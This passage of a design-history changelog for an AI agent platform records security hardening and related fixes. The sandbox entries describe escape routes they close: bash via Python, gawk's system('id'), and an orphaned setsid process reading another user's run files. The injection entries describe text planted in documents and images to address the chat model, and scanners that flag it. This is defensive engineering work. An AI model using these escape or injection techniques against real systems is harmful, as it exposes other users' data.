Files: better-n8n-frontend/tailwind.config.js, better-n8n-frontend/src/components/ui/Modal.tsx, better-n8n-frontend/src/components/ui/IconButton.tsx, better-n8n-frontend/src/components/ui/Button.tsx, better-n8n-frontend/src/features/chat/components/ChatHistorySidebar.tsx, better-n8n-frontend/tests/e2e/mobile-layout.spec.ts

The rule: below `md`, every control is at least 44 x 44 px with a name, and hover, right-click, long-press and keys are only shortcuts to something visible. Eleven agents wrote `h-11` / `min-h-11` for it and every one measured 39 px in the browser: `:root` has `font-size: 14px`, and Tailwind's `11` is 2.75rem. `spacing.11` is now pinned to `44px` in `tailwind.config.js`, so the class says what it means whatever the root size. Only the browser caught this; unit tests cannot, so `mobile-layout.spec.ts` has a "touch targets" block that measures every visible control on five routes (`data-touch-exempt` for inline prose links only). Two more things the same pass fixed: `Modal` is a bottom sheet on phones and only locks scroll and takes Escape while `open` (a Modal kept mounted with `open={false}` used to lock the page), and the closed chat-history drawer is `invisible`, because at `w-0` it was clipped but its buttons were still in the tab order.

## H-165 · One approval vocabulary, always visible, picked where you type on a phone (2026-11-19)

Files: better-n8n-frontend/src/types/agentConfig.ts, better-n8n-frontend/src/features/chat/lib/approvalTone.ts, better-n8n-frontend/src/features/chat/components/ChatHeader.tsx, better-n8n-frontend/src/features/chat/components/ComposerMoreSheet.tsx, better-n8n-frontend/src/features/chat/components/ThisChatMenu.tsx, better-n8n-frontend/src/features/chat/components/StandaloneChat.tsx, better-n8n-frontend/src/pages/AgentBuilder.tsx

Chat and the builder typed the same four labels twice and called the control two names ("Approval rule", "Autonomy"). Both now read `AUTONOMY_COPY` and say "Approval"; the values did not change. The level's tone (`APPROVAL_TONE`) colours the composer border, so the level shows without opening anything, and `full` says "Never asks". Memory, sharing, cost and the encryption line moved behind one "This chat" button, with a dot when memory is off or the chat is shared, so that state is not hidden. On a 390 px phone the header could not hold the title, the approval select and the model, and the title collapsed to "N…"; so on phones the level is a coloured chip in the composer that opens the "+" sheet, which lists the four levels with their hints (H-132 put the mode in the composer). Desktop keeps the header select.

## H-166 · A failed run says why in plain words, and Retry is offered only where it means something (2026-11-19)

Files: better-n8n-frontend/src/lib/explainRunError.ts, better-n8n-frontend/src/components/activity/HistoryList.tsx

`error_message` is raw backend text. `explainRunError` matches fragments of the real sentences (the test quotes one per rule, from `llm/access.py`, `agents/agent/runtime.py`, `agents/budget.py`, `agents/admission.py` and LangGraph's recursion limit) to a headline and at most one link; the raw text stays under "Details", and unmatched text gets a generic headline, never a guess. Order matters: credits before key, because the out-of-credit sentence names "Credentials". Retry re-runs `input_data.goal` through `agentsService.execute` after a confirm (it costs credits). It is hidden, not disabled, for delegated runs (the parent decides), runs with no recorded task, and **eval runs**: a retry outside its sweep would start an ordinary run the eval page never scores.

## H-167 · A rule two screens need lives in lib/, once (2026-11-19)

Files: better-n8n-frontend/src/lib/connectionStatus.ts, better-n8n-frontend/src/pages/Connections.tsx, better-n8n-frontend/src/features/chat/lib/setupSteps.ts, better-n8n-frontend/src/lib/notificationLink.ts, better-n8n-frontend/src/components/settings/NotificationsTab.tsx, better-n8n-frontend/src/lib/commandMenu.ts

Three new screens needed a rule an older page already held privately, and the first versions copied it. The chat's "Get set up" card copied Connections' `statusOf`; it now calls `lib/connectionStatus.ts`, which Connections uses too, so "connected" means one thing. The bell's panel and Settings → Notifications each had a link allow-list (the old one listed `/chat`, which is not a route); both call `notificationLink`, which follows only `data.action_url` and only to a known app route. Cmd+K needs the Settings sections, which `Settings.tsx` does not export; the copy in `lib/commandMenu.ts` has a test that reads `Settings.tsx` and fails on drift. Cmd+K reads the react-query cache and never fetches, so opening it costs nothing.

## H-168 · System prompts in cache order: fixed rules first, role next, date last (2026-11-23)

Files: Backend/chat/turn/prompts.py, Backend/agents/agent/runtime.py, Backend/chat/tests/test_context.py, Backend/agents/tests/test_agent_runtime.py

A provider reuses a cached prompt only up to the first byte that differs. Both system prompts put the varying parts early, so most of the fixed text after them was paid at full price.

**Chat.** The session's role (a custom session prompt or `DEFAULT_IDENTITY`) used to be the first line, so any custom prompt broke the prefix for every rule after it. Now the prompt opens with `PLATFORM_OPENER`, then CONTEXT, `CORE_RULES` and the memory rule, then `### YOUR ROLE ###` and the user's memory last. About 98% of the text (11.1k of 11.3k characters) is shared across every session of every user. The clock and mode already ride the trailing context message (`build_context_update`).

**Agents.** `build_system_prompt` put the agent's name, brief, skills and KBs first, then **the date**, then the long fixed WORKING METHOD rules. A new day therefore re-billed the rules on every run, and a `useEnvironment` agent re-billed them every minute. The fixed lines now form one constant, `AGENT_CORE_RULES`, which leads every agent prompt and is identical across agents (about 2.9k characters). Then come the role, brief, skills, KBs, playbooks, limits, files and output contract. The delegation `BRIEFING`, which differs per fan-out, and the date come last, in that order.

**New architecture in the rules.** Both prompts now cover the following. Chat's new rule 15 is LONG JOBS, and the memory rule is now 16. The agent side has a WHAT ARRIVES WHILE YOU WORK section.
- Mid-run messages: follow the newest; notices are information.
- `<task-reports>` arrive by themselves, so don't poll and don't finish while workers run.
- A paused worker waits for the person in the Inbox, and the lead waits with it.
- `read_tool_output` reads a cut result.
- Old steps fold into a checkpoint note.
- `<reasoning-summary>` is the model's own shortened reasoning and must never appear in a reply (H-157, H-160).

The search_solutions rule moved into `AGENT_CORE_RULES`, so it is not said twice.

Rule: nothing in `PLATFORM_OPENER`, `CORE_RULES` or `AGENT_CORE_RULES` may depend on the user, agent, run or clock. `CacheOrderTests` and `test_the_fixed_rules_lead_and_the_date_is_last` pin the order.

## H-169 · JavaScript and allowlisted commands in the sandbox, and no program the model chose (2026-11-24)

Files: Backend/sandbox_service/commands.py, Backend/sandbox_service/launch.py, Backend/sandbox_service/executor.py, Backend/sandbox_service/runner.py, Backend/sandbox_service/server.py, Backend/sandbox_service/Dockerfile, Backend/sandbox/engine.py, Backend/sandbox/service_client.py, Backend/chat/tools/sandbox.py, Backend/agents/grants.py, Backend/agents/agent/runtime.py, Backend/sandbox_service/tests/test_commands.py, Backend/sandbox_service/tests/test_languages.py, Backend/chat/tests/test_sandbox_languages.py

The sidecar ran only Python. It now also runs JavaScript/TypeScript (`execute_javascript`) and a pipeline of allowlisted text commands (`run_command`). Both are `read`, ride the `codeExecution` grant, and exist only on the sidecar (`requires="sidecar"`, `SIDECAR_ONLY_TOOLS`): the in-process engine cannot confine Node or a native program, so on it they are not offered.

**The user's rule was "prebuilt commands, not any bash command".** Three things make that true rather than nominal:
1. **No shell anywhere.** A stage is a command name plus an argument list, exec'd directly, so shell syntax in an argument is text. The allowlist (`commands.py::COMMANDS`, authoritative; `RUN_COMMAND_NAMES` is the model's copy, kept equal by a test) holds text tools only and leaves out anything that can start a program: shells, interpreters, `env`, `xargs`, `find`, `timeout`, `tar`, `zip`, `split`, `sqlite3`. `sed` and gawk always get `--sandbox`; `sort --compress-program` is refused, including getopt's prefix spellings.
2. **One `execve` per process** (`launch.py`). Each stage installs a seccomp filter in which `execve` passes only when its path pointer is the buffer we filled, then exec's with that buffer. A flag the allowlist missed still cannot start a second program: gawk *without* `--sandbox` cannot run `system("id")`. It fails closed if pyseccomp is missing.
3. **Python lost `execve` too** (`runner.py`). Before this, `subprocess.run(["bash", ...])` inside `execute_python` ran any command at all, which would have made the allowlist pointless. numpy and pandas don't exec; the filter is still best-effort there because it predates this guard.

**Node** is the bare binary from `node:22.18.0-bookworm-slim` (no npm), with `--permission` (no child processes, workers, addons, or files outside the run folder) and a heap cap. Measured: V8 needs ~1 GB of *address space* to start, so the sidecar's `RLIMIT_AS` killed it at 256 and 512 MB; Node runs are capped with `RLIMIT_DATA`, which still fails a 600 MB allocation under 256 MB. TypeScript is stripped by Node itself (`--input-type=module-typescript`, `--experimental-transform-types` for enums, warning suppressed). Node's permission model does not block sockets; the seccomp network block and the network-less container do.

**Known gap, not new:** all runs share one uid in one container, so a run could read a *concurrent* run's `/tmp/sbx-*` folder. Same for Python before this change. Fixing it needs a uid per slot or a container per run.

Tests run in the real image with prod's flags (read-only, cap_drop ALL, no-new-privileges, no network): `sandbox_service/tests/test_languages.py`. They skip on Windows.

## H-170 · A Unix user per sandbox slot, and nothing alive between runs (2026-11-24)

Files: Backend/sandbox_service/executor.py, Backend/sandbox_service/server.py, Backend/sandbox_service/Dockerfile, docker-compose.yml, docker-compose.prod.yml, Backend/sandbox_service/tests/test_isolation.py

**The leak, measured.** Every sandbox run used to execute as the same user in one container. A Python run forked a child that called `setsid` (leaving the process group, so the timeout `killpg` missed it) and closed its pipes, so the run finished normally. The child lived on and read the *next* run's input file out of `/tmp/sbx-*`. That is one user reading another's documents, and it predates `run_command` (H-169 called it a concurrent-only gap; it was worse).

**The fix: a user per slot.** The server's concurrency semaphore became a queue of slot numbers. Slot *n* runs as uid/gid `20000 + n` (`sbx1`..`sbx8` in the Dockerfile):
- The run's folder (`work/` as cwd, `tmp/` as HOME and TMPDIR) is chowned to that user with mode 0700, and `/tmp` is 0711 (set by compose, and by the executor on first use), so a run cannot list `/tmp` or write to it.
- Before and after every run, `_reap` runs `kill(-1, SIGKILL)` *as the slot's user*. Linux reaches every process that user owns, setsid or not, and nothing of anyone else's, so the server needs no `CAP_KILL`. A timeout reaps the same way.
- `RLIMIT_NPROC` caps a slot at 64 processes, so a fork bomb is bounded per slot.
- `init: true` makes tini PID 1, so killed orphans are reaped instead of piling up against `pids_limit`.

**Root with four capabilities.** Switching users needs privilege, so the server now runs as root with `cap_drop: ALL` plus `SETUID`, `SETGID`, `CHOWN` and `DAC_OVERRIDE` (to read outputs and delete the folder). It never runs model code: `subprocess` switches the child to the slot's user before `preexec_fn`, and leaving uid 0 clears every capability. `_slot_user` refuses to run anything as root without a valid slot, so forgetting the argument fails instead of running untrusted code as root. Off the image (Windows, a non-root Linux dev box) there is no user to switch to, and runs execute as the caller, as before.

**Still not isolated** (measured, documented in SANDBOX_EXECUTION.md and SAFETY_AND_GUARDRAILS.md gap 11): `/proc` has no `hidepid`, so a run can read the *command line* of a `run_command` stage in the other slot at the same moment, for example a grep pattern. Files, stdin, environment and open files stay private. Python and JavaScript code travels on stdin, not argv. The kernel is shared. The next steps are gVisor (`runtime: runsc`) or a microVM per user (`COMPUTE_ISOLATION_PLAN.md`). A userns/pid-namespace sandbox like bubblewrap would hide `/proc`, but it needs a custom seccomp profile allowing `unshare`, which widens the kernel attack surface.

**Deploy:** the image and `docker-compose.prod.yml` must ship together. The new image without `cap_add` cannot switch users and every run fails. The old image with the new compose works, but it is not isolated.

Tests: `sandbox_service/tests/test_isolation.py` (image only, as root): a run's uid, `/tmp` closed, another slot refused a run's file even given the exact path, the setsid spy dead before the next run, the fork bomb capped and cleaned up.

## H-171 · A send waits for the person watching (2026-11-24)

Files: Backend/messaging/holds.py, Backend/messaging/models.py, Backend/messaging/migrations/0003_pendingsend.py, Backend/messaging/views.py, Backend/messaging/urls.py, Backend/messaging/tasks.py, Backend/messaging/tests/test_holds.py, Backend/chat/tools/talk.py, Backend/chat/tools/google/gmail.py, Backend/chat/tests/test_gmail_hold.py, Backend/agents/scheduler.py, Backend/agents/tests/test_scheduler.py, Backend/notifications/models.py, Backend/notifications/migrations/0008_alter_notification_type.py, Backend/workflow_backend/settings/base.py, Backend/.env.example, Backend/docs/API.md, Backend/docs/SAFETY_AND_GUARDRAILS.md, Backend/messaging/README.md, CLAUDE.md

A message or email sent while a person is watching now waits `OUTBOUND_HOLD_SECONDS` (20) in a `PendingSend` row, so they can cancel it. The window exists so a watching person can catch a mistake before it leaves. Once a message is sent it cannot be unsent, and the two send tools used to send at once. Unattended runs (`trigger`, `orchestrator`, `mission`) keep the immediate send, as D12 says: nobody is watching them, and the recipient allowlist and the daily cap already guard them. Evals are excluded too, although `eval` is not in `UNATTENDED_CALLERS`: nobody watches an eval, and a send held past its run would land after the run had ended.

Every change of state is one conditional `UPDATE` in `messaging/holds.py`. The timer, Cancel, Send now and the periodic sweep therefore cannot send the same message twice. A send interrupted mid-delivery is never retried. A row left in `sending` for five minutes becomes `unknown`, and the user is told it may or may not have gone out (D14). When the provider accepted a message and only our outbox write failed, the row is `sent`, because telling the user a delivered message was not sent would invite a second send. A cancelled hold still counts toward the daily cap (D13). The two tools were split into a checking half, which runs in the tool, and `deliver_message` / `deliver_gmail`, which the timer can call without a run's context. The unheld path returns exactly what it returned before, and tests pin that output.

## H-172 · Undo is net effect per target, and never overwrites newer work (2026-11-24)

Files: Backend/logs/undo.py, Backend/logs/views.py, Backend/logs/urls.py, Backend/logs/serializers.py, Backend/logs/queries.py, Backend/logs/README.md, Backend/logs/tests/test_undo_documents.py, Backend/logs/tests/test_undo_api.py, Backend/docs/API.md, Backend/.importlinter, Backend/inference/versions.py, Backend/inference/recycle.py, Backend/inference/vfs.py, Backend/inference/office_edit.py

A revert puts back one row per target, not one step per action (D1). The row keeps the state before the set first touched the target, so the undo needs only the copy taken before the run began (the first version the set stamped, D3). Before a row is put back, the target is compared with the state the run left it in: the etag, the bin state, the folder and the name. Anything different means the change is **skipped** with a plain note, and the user's work is not touched. There is no force option (D2). A file the user edited after the run keeps their text, and the run's text stays reachable as a `restore` version. Version copies from a tool call are stamped only when they are `agent` or `restore` (D16). An `app` copy inside a tool call is the render of the user's pending draft, and stamping it would let a revert drop the draft's edits.

A revert is refused, not skipped, while a run or chat turn in the tree is still live (409, naming the worker). The set moves through `reverting` under one conditional update, so two presses at once cannot both run. That lock accepts `reverted` as well as `open`, `closed` and `partial`, so a second press is a no-op instead of a refusal, and a skipped change can be retried later. Untracked rows are listed as not revertible and are never written to.

Tests: `logs/tests/test_undo_documents.py`, `logs/tests/test_undo_api.py`.

## H-173 · Change sets cross the detached boundary by id, and a worker's set exists from its first step (2026-11-25)

Files: Backend/logs/changes.py, Backend/chat/turn/agent.py, Backend/chat/turn/pipeline.py, Backend/chat/tools/agents.py, Backend/chat/tools/tasks.py, Backend/agents/agent/runtime.py, Backend/agents/tests/test_change_parent.py, Backend/chat/tests/test_change_close.py, Backend/logs/tests/test_undo_tree.py, Backend/workflow_backend/background.py

A chat's undo must reach what its workers wrote, but the binding is a ContextVar and `spawn()` starts every detached task in an empty context, so it can never flow to a worker on its own, and must not: the worker is a different owner. The three tools that start workers (`run_agent`, `invoke_subagent`, `start_tasks`) therefore take the chat's set id while the binding is live and pass it as `change_parent_id`. `start_tasks` takes it once in the tool body, because its spawned `_run()` would see nothing. `_dispatch_one` binds on every call, binding `None` when a turn has no owner, because `invoke_subagent` awaits its child inline in the same context and an unowned child (an eval) would otherwise record into the parent's set (D18).

The plan said a run's set is created on its first change. That lost the link for a worker that paused for approval before writing anything: its resume made a set with no parent. `run_agent` now opens the set at the start of any run that has a parent (`changes.open_run_set`), so the link is on the row before any pause. A chat set is keyed by the user's message, not `turn_id`, because the message survives an approval pause and the turn id does not (D6). It is closed when the answer is saved, when the turn is interrupted, and when a provider error ends it. Never on a pause. The answer carries the count in `metadata['changes']`. Tests: `agents/tests/test_change_parent.py`, `chat/tests/test_change_close.py`, `logs/tests/test_undo_tree.py` (undoing the chat answer puts back the worker's file, and is refused while the worker runs).

## H-174 · Tests script the model at the wire; recordings, a frozen clock, and CI running again (2026-11-24)

Files: .github/workflows/backend.yml, .github/workflows/frontend.yml, Backend/llm/testing.py, Backend/llm/recorded.py, Backend/llm/tests/recordings/, Backend/llm/tests/test_recorded_providers.py, Backend/llm/tests/test_no_model_fakes.py, Backend/llm/tests/test_scripted_model.py, Backend/llm/handlers/llm_nodes.py, Backend/core/safety/moderation.py, Backend/workflow_backend/testclock.py, Backend/workflow_backend/tests/test_testclock.py, Backend/inference/tests/test_vfs_hardening.py, Backend/chat/tests/test_chat_transcript.py, Backend/chat/tests/test_curation_e2e.py, Backend/chat/tests/test_context_overflow.py, Backend/chat/tests/test_attachment_prefix.py, Backend/chat/tests/test_auto_reviewer.py, Backend/chat/tests/test_auto_mode.py, Backend/chat/tests/test_injection_model_check.py, Backend/requirements.txt, Backend/requirements-linux.txt, Backend/.gitignore, Backend/docs/TESTING.md

**CI was not running.** The two workflows lived in `Backend/.github/` and `better-n8n-frontend/.github/`. GitHub reads workflows only from `.github/workflows/` at the repo root, so they stopped running when the repos were merged into one (2026-09-27), and `gh api .../actions/workflows` listed none. Everything since then that "CI enforces" (the import contracts, the migration check, the frontend lint baseline) was enforced only when someone ran it by hand. Both now live at the root with `working-directory` and path filters, on pushes to `main`/`develop` and on pull requests.

**No test fakes the model above the wire.** About 75 patch sites in 32 files replaced `llm.access.stream`, `llm.access.complete`, `_build_request`, or the auto-mode judge. All now use the scripted model, and `llm/tests/test_no_model_fakes.py` fails on the next one. The kit's seam widened from `openai_compatible.shared_client` to every module holding `workflow_backend.httpclient.shared_client`, so model calls outside the funnel (the injection check) draw on the same script. `always(fn)` answers each remaining call from the request as sent, for models whose answer depends on what they were offered. A test that must not reach the model scripts nothing; a call fails it.

What running the real funnel found:
- **Ollama (five bugs).** The streamed path, which agent turns use, sent no tools and ignored `tool_calls`, so an Ollama agent could never call a tool. Reasoning in `message.thinking` was dropped. Usage carried durations, not token counts. Images went as OpenAI content parts instead of `/api/chat`'s `images` list. A run's second pass replayed tool-call arguments as JSON strings where Ollama takes an object. Ollama also opened a private `httpx.AsyncClient` per call, as did the injection check: no pooling and no seam. Both now use the shared client.
- **Tests that passed for the wrong reason.** The chat-compaction and curation end-to-end tests read the history *handed to* the funnel. Through the real funnel, the final guard (`clamp_input`) counts tool definitions, and the full chat catalogue's schemas (~33k tokens) exceeded their 9k/12k budgets, so every request that left had been trimmed to nothing. The tests now run with the tools they call. The curation test also asserts the funnel's trim notice never appears, so curation, not the last-resort guard, is what kept the run in budget. The overflow fake had re-implemented `clamp_input` inside the test; it now measures what the real one produced.
- The timing assertion in `test_gates_are_decided_concurrently` became a barrier.

**Recorded provider HTTP** (`llm/recorded.py`) replays saved exchanges through the same seam (plus module-level `httpx.get`/`post`). Each file states its `source`. Only the decision-model listing is `recorded`. The rest are `from-docs`, written from each provider's published reference because no Ollama server, ChatGPT sign-in or paid key was at hand. They pin the parser to the documented format, and each `note` says how to re-record. A missing recording fails in CI and skips locally. `Backend/.gitignore` ignores `*.json` (data dumps), so `llm/tests/recordings/*.json` is excepted.

**The clock** (`workflow_backend/testclock.py`, `time-machine`) freezes wall time and moves it on request. `time-machine` 2.16 also froze `time.monotonic` on Windows, which hung every `asyncio` wait, so the helper restores the real monotonic clock. It fixed the known Windows flake `test_fresh_version_writes`: a file's version is its `updated_at`, and two writes in one ~15 ms tick shared it.

Rules: script the model at the wire or replay a recording; give a test with a small context budget a small tool list; to make time pass, move the clock; to prove concurrency, use a barrier.

## H-175 · Custom MCP servers retired behind a switch, not deleted (2026-11-23)

Files: Backend/mcp_integration/client.py, Backend/mcp_integration/views.py, Backend/agents/config.py, Backend/workflow_backend/settings/base.py, Backend/workflow_backend/settings/test.py, Backend/mcp_integration/tests/test_custom_servers_retired.py, better-n8n-frontend/src/lib/features.ts, better-n8n-frontend/src/pages/Connections.tsx, mobile-native/src/lib/features.ts, mobile-native/src/features/connections/ConnectionsScreen.tsx, mobile-native/src/features/connections/ConnectionDetailScreen.tsx

**Users can no longer add their own MCP server; connectors come from the curated catalogue only** (`Backend/docs/CONNECTOR_CATALOGUE_PLAN.md`, Phase 0). The user asked for it "commented out", so it is a switch and not a deletion: `MCP_CUSTOM_SERVERS_ENABLED` (off in every environment) plus one constant per app (`CUSTOM_MCP_SERVERS` in each `lib/features.ts`). Commented-out code is not type-checked or linted, so it rots, and bringing it back would mean un-commenting three apps by hand. **One predicate does the work:** `_visible_servers_queryset` drops user-owned rows when the switch is off, and every reader of "which servers" goes through it (both doors, the builder picker, `visible_server_ids_sync`, the benchmark installer); the only direct `MCPServer.objects` read outside it is `permissions._server_for`, which reads metadata to decide gating and cannot widen anything. The viewset answers create with 403 `custom_servers_disabled` and every other action on an owned row with the same 404 an unknown id gets, **except DELETE**, so an owner can still clean up. **An agent naming a retired server keeps the id.** The validator accepts it (`retired_server_ids_sync`) instead of refusing an unrelated edit, and it must not drop it: dropping the only id leaves `connectors` empty, which means *unrestricted*, so retiring a server would have widened the agent to every curated connector. A kept id resolves to no server at run time, which can only take tools away. **The test settings keep the switch on**, because the MCP suites use a user-owned row as the simplest fixture for the engine (pooling, credentials, toggles); `test_custom_servers_retired.py` turns it off to test what users get, and asserts that `base.py` ships it off so production cannot inherit the test value.

## H-176 · Envelope tag kept across a resume; raw documents scanned (2026-11-24)

Files: `Backend/chat/turn/agent.py` (`run_turn`, `_restore_untrusted_tag`, `prepare_attachments`, `RAW_FILES_NOTICE`), `Backend/chat/turn/pipeline.py` (taint block, notice), `Backend/chat/tests/test_untrusted_envelope.py`, `Backend/chat/tests/test_raw_document_scan.py` (both script the model at the wire, H-174), `Backend/docs/SAFETY_AND_GUARDRAILS.md` §2 and §5 (gaps 9 and 10).

Two gaps from `docs/INJECTION_GAPS_PLAN.md`, closed together.

**The tag holds across a resume.** Each request made a new `untrusted_tag`, so a run paused for an approval and resumed carried two tags in one transcript. The tag now rides in graph state (`metadata["untrusted_tag"]`, set when a run starts). A resume reads it back from the checkpoint and rebuilds the turn with it before the graph runs, and the config's `turn` is updated too, since the nodes read it from there. A checkpoint written before this change has no key and keeps the fresh tag. A new turn on the same thread still gets its own tag. The key is removed from the `TurnResult` metadata, because that metadata is saved with the message.

**Raw documents are scanned.** A PDF or office file sent as a `file` block was never checked, though its text is already stored on the attachment. `prepare_attachments` now returns the text of the raw non-image, non-video attachments as `scan_text`. The pipeline runs it through the pattern check in every mode and the model check in auto/full, the same as described text. Scanned text is not put into the prompt, because the model reads the file block itself. The question carries one trusted line (`RAW_FILES_NOTICE`) saying attached files are third-party content.

Still open: raw images (checked by a vision model in Phase 3 of the plan) and scanned PDFs with no text layer.

## H-177 · Signing out forgets the conversation the browser kept (2026-11-17)

Area: security  
Files: better-n8n-frontend/src/lib/accountData.ts, better-n8n-frontend/src/lib/__tests__/accountData.test.ts, better-n8n-frontend/src/contexts/AuthContext.tsx, better-n8n-frontend/src/features/chat/components/StandaloneChat.tsx, better-n8n-frontend/src/lib/transcriptCache.ts

**Signing out forgets the conversation the browser kept (2026-11-17).** Found
while checking the preview pane by hand: a new account signing in on the same
browser saw the previous account's conversation. Sign-out cleared only the
tokens, but the chat keeps `aiaas_ui:chat.lastSessionId` and a copy of that
transcript (`transcriptCache.ts`) so a reload paints at once; the next user's
chat page restored the id, painted the copy, and when the server answered 404
the error was only logged, so the other person's messages stayed on screen.
Two layers now: `lib/accountData.ts` treats the transcript copy, the last
conversation, auth drafts and the pane's `pane:*` tabs as one account's
content. `forgetAccountData()` runs at sign-out (with the in-memory query
cache), and `claimAccountData(userId)` runs **before any page renders**
(inside the profile query and each sign-in callback), so a different account,
or data written before ownership was recorded, finds nothing; this also covers
a session that ended without a sign-out. And `loadConversation` clears what
it painted when the fetch is a 404. Preferences and guest drafts are kept.
One cost: on first load after this ships, everyone's cached transcript and
drafts are dropped once, because no owner was recorded yet.

## H-179 · An OpenAPI operation's fixed header is sent for it (2026-11-25)

Files: Backend/chat/tools/apicaller.py, Backend/datasources/tests/test_data.py, Backend/inference/recents.py, Backend/inference/tests/test_recents.py, Backend/docs/CONNECTOR_CATALOGUE_PLAN.md, DESIGN_HISTORY.md

**An operation's fixed header is sent with the call.** Cal.com v2
needs a `cal-api-version` header whose date differs per endpoint, and
`call_api` sent no spec headers at all, so only `/me` worked. Now a header
parameter that an operation declares as `required` and fixes with one `enum`
value or a `default` is sent with that operation (`_fixed_headers` in
`chat/tools/apicaller.py`, path-level parameters applied unless the operation
redefines them, `$ref`s into `components/parameters` followed). A fixed header
never replaces what auth set (`User-Agent`, `Authorization`), and a choice of
values is not guessed. `calcom.json` still declares no such parameter: the spec
gives no date, so the dates are not in the repo and the card is unchanged
until someone checks them against the Cal.com reference.

**Two opens on one clock tick keep their order (2026-11-25).** The recents
listing ordered by `-opened_at, -id`, which is deterministic, but on Windows
two opens within one ~15 ms tick tie, and the tie fell to row id: a file
re-opened in the same tick ranked below the file opened just before it. The
test `test_opens_in_the_same_clock_tick_keep_their_order` showed `[2, 1] != [1, 2]`
in a full run. `_open_instant()` (`inference/recents.py`) now stamps each open
strictly after the user's newest open (one microsecond later when the clock
has not moved), so the id tie-break is never the thing that decides a real
order. The regression test uses `frozen_clock`, so the tie is forced, not hoped for.

## H-182 · An OpenRouter key shows the credit it has left (2026-11-25)

Area: credentials, llm, frontend, mobile
Files: Backend/llm/balance.py, Backend/credentials/views.py, Backend/credentials/tests/test_balance.py, Backend/credentials/README.md, Backend/docs/API.md, better-n8n-frontend/src/api/credentials.ts, better-n8n-frontend/src/lib/credentialBalance.ts, better-n8n-frontend/src/lib/__tests__/credentialBalance.test.ts, better-n8n-frontend/src/components/credentials/CredentialBalanceLine.tsx, better-n8n-frontend/src/pages/Credentials.tsx, mobile-native/src/features/credentials/balance.ts, mobile-native/src/features/credentials/api.ts, mobile-native/src/features/credentials/types.ts, mobile-native/src/features/credentials/queries.ts, mobile-native/src/features/credentials/CredentialDetailScreen.tsx

A user's own OpenRouter key now shows what it has left: "$9.53 left of $10.00 ·
$0.01 today", or "$4.78 used · no limit" when the key has no limit. The
answer comes from OpenRouter's `GET /api/v1/key`, with `GET /api/v1/credits`
read too when the key may see the account. `GET /api/credentials/<id>/balance/`
is the one route. It is owner-scoped, so an unknown id and someone else's id
are the same 404; any other credential type is a 400.

Why it is a read on demand and not a metered call: it is for a person looking
at their own bill, so it never goes through `llm/access.py`, never charges
`UserProfile.credits_remaining`, and is not counted as a model call. The key is
decrypted the way verify decrypts it (one `accessed` audit row). The key is
sent only as the bearer header and never returned or logged. A provider failure
is a 200 with `available: false` and the reason, so the page says why instead
of showing an empty row. Only good answers are cached (60 s, keyed by a hash of
the key), so a failure is asked again the next time someone looks.

The web and the phone check on demand (a button), never on render and never
on a poll: a card with ten keys costs ten requests only when someone asks. The
phone formats dollars by hand because Intl currency output is not reliable on
every Android JS engine.

## H-180 · SSRF guard reads wrapped IPv4; secrets kept out of logs and API results (2026-11-25)

Area: security  
Files: Backend/core/safety/net.py (commit a0f98c5), Backend/core/tests/test_net.py, Backend/core/safety/security.py, Backend/core/tests/test_log_secrets.py, Backend/workflow_backend/settings/base.py, Backend/chat/tools/apicaller.py, Backend/chat/tests/test_call_api_guards.py, Backend/datasources/auth_template.py, Backend/datasources/tests/test_api_auth_template.py, Backend/docs/SAFETY_AND_GUARDRAILS.md

The SSRF guard judges an IPv6 address by the IPv4 address it carries. IPv4-mapped (`::ffff:10.0.0.1`), NAT64 (`64:ff9b::/96`), 6to4 and Teredo literals are checked as the v4 inside them, so a private address hidden in a v6 literal is refused. A DNS answer that cannot be parsed fails closed. NAT64 networks still work: the public v4 inside a `64:ff9b::` address is allowed, because judging the wrapper itself would block every public site on a DNS64 network.

Some API cards send their key in the query string (Trello, Pipedrive, OpenWeather). httpx logs each request URL at INFO, and the filter read only `record.msg`, so the URL, key included, reached the console through `record.args`. Now httpx and httpcore log at WARNING, and `SensitiveDataFilter` scrubs the arguments as well as the message and blanks secret-named query parameters (`key`, `token`, `appid`, `api_key`, `access_token`, `sig`...) wherever a URL appears.

`call_api` refuses a connection whose API card is switched off, or whose card row is gone: the card's `MCPServer.enabled` is the kill switch, and it had been ignored. It also blanks every resolved credential value from the response, at any depth, before the model sees it or a saved copy is written. A stored auth template with a line break is refused by `check_parts`, and a bad stored template returns a tool error instead of an uncaught ValueError or a silent call with no sign-in.

Not scrubbed: a binary response saved to the user's files (`_save_binary`). A file has no string to match, so the key is only protected if the vendor does not echo it into a file.

## H-178 · Raw images get a vision injection check (2026-11-25)

Files: `Backend/core/safety/moderation.py` (`image_injection_check`, `first_image_injection`, `image_check_enabled`, `IMAGE_INJECTION_POLICY`), `Backend/chat/turn/agent.py` (`check_raw_images`), `Backend/chat/turn/pipeline.py` (taint block), `Backend/workflow_backend/thresholds.py` (`INJECTION_CHECK_MAX_IMAGES`), `Backend/workflow_backend/settings/base.py` and `test.py` (`INJECTION_IMAGE_PROVIDER`, `INJECTION_IMAGE_MODEL`), `Backend/chat/tests/test_image_injection_check.py` (scripts the checker at the wire, H-174), `Backend/docs/INJECTION_GAPS_PLAN.md` (Phase 3), `Backend/docs/SAFETY_AND_GUARDRAILS.md` §5 (gap 9), `CLAUDE.md` (env list, Model IDs).

An image sent raw is read by the chat model, and no text check reads its pixels, so text written into a picture reached the model with nothing marking the turn as tainted (H-176 left this open). Option A of the plan is built: a vision model answers, for each raw image, whether it addresses an AI, with the same `yes: <quote>` / `no` answer and the same reader (`_read_injection_answer`) as the text check.

**What is checked.** `agent.check_raw_images` takes the attachments `prepare_attachments` returns as raw. A described image is a pointer the model never sees, so it is not read. It runs in `auto`/`full` only, after the pattern check and the text checks found nothing, and a hit sets `initial_taint="upload"`. The first `INJECTION_CHECK_MAX_IMAGES` (4) raw images of a turn are checked; the rest are logged as unchecked. The images are asked concurrently under one `CONTENT_MODERATION_TIMEOUT_S`.

**Cache and fail-open.** Verdicts are keyed by `sha256(bytes)` in the same LRU as the text check, so an image replayed from history (`recent_attachments`) is not billed again. A timeout, a provider error or an unreadable answer passes the image and is not remembered.

**Model.** `openrouter` / `meta-llama/llama-4-scout`, the same model as the `auto` reviewer, chosen for a one-word reply with no reasoning tokens. A blank `INJECTION_IMAGE_MODEL` switches it off, and so does a provider other than `openrouter`, because the call goes to OpenRouter's endpoint only. The call uses the same pooled client as `injection_check`, on the platform key.

**Deviations from the plan.** Scanned PDFs with no text layer (rendering page 1 and checking it) are not built; gap 9 stays open for them and for images past the fourth. The labelled measurement run (clean and planted screenshots) is still to be approved, since it calls a paid model, so the hit rate and false-positive rate are not yet recorded.

